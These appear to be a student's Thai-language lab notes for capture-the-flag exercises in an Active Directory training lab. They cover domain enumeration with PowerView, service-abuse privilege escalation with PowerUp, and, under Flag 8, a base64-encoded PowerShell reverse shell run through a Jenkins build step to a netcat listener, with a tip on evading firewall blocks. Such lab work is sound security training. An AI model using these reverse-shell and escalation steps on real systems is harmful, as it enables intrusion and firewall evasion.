### Flag 1

```powershell
Get-DomainGroupMember -Identity "Enterprise Admins" -Domain moneycorp.local 
```

---
### Flag 2

```powershell
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "RDPUsers"}
```

---
### Flag 3

**ขั้นที่ 1 — หา gplink จาก OU ก่อน**
```powershell
Get-DomainOU -Identity "StudentMachines" | select gplink
```

**ขั้นที่ 2 — เอา GUID จาก gplink ไปหา GPO**
```powershell
Get-DomainGPO -Identity "{GUID ที่ได้มา}"
```

---
### Flag 4

```powershell
Get-DomainTrust -Domain dollarcorp.moneycorp.local
```

---
### Flag 5

```powershell
. .\PowerUp.ps1

Invoke-AllChecks #ได้ flag แล้ว
```

```powershell
Invoke-ServiceAbuse -Name 'AbyssWebServer'
```

```powershell
net localgroup Administrators #เช็คดู
```

```powershell
runas /user:john cmd.exe 
```


---
### Flag 6


---
### Flag 7

```http
http://172.16.3.11:8080/ <-- เยี่ยมชมหน้าเว็บแล้ว login builduser:builuser -->
```

---
### Flag 8

ทำ RevShell บน Jenkins ก่อน

**ขั้นที่ 1 — Encode script เป็น base64 บน Student VM**
```powershell
$script = Get-Content C:\AD\Tools\Invoke-PowerShellTcp.ps1 -Raw
$script += "`nPower -Reverse -IPAddress 172.16.100.68 -Port 443"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($script)
$encoded = [Convert]::ToBase64String($bytes)
$encoded | clip
```

**ขั้นที่ 2 — เปิด nc Listener รอก่อน**
```powershell
C:\AD\Tools\netcat-win32-1.12\nc64.exe -lvp 443
```

**ขั้นที่ 3 — ใส่ใน Jenkins Build Step**
```
powershell.exe -EncodedCommand <base64ที่ copy ไว้>
```

**ขั้นที่ 4 — กด Build Now**
```
รอ shell กลับมาที่ nc ครับ
```


## ทำไม EncodedCommand ถึงได้ผล

```
HFS ❌ — Firewall บล็อก
iwr  ❌ — Firewall บล็อก
EncodedCommand ✅ — ไม่ต้องโหลดไฟล์จากภายนอก
                    ยัด script เข้าไปตรงๆ เลย
```

---

## จดไว้ครับ — Pattern นี้ใช้บ่อยมาก

```
Network บล็อก HTTP
        ↓
ใช้ EncodedCommand แทน
        ↓
ไม่ต้องพึ่ง HTTP Server เลย
```

🎯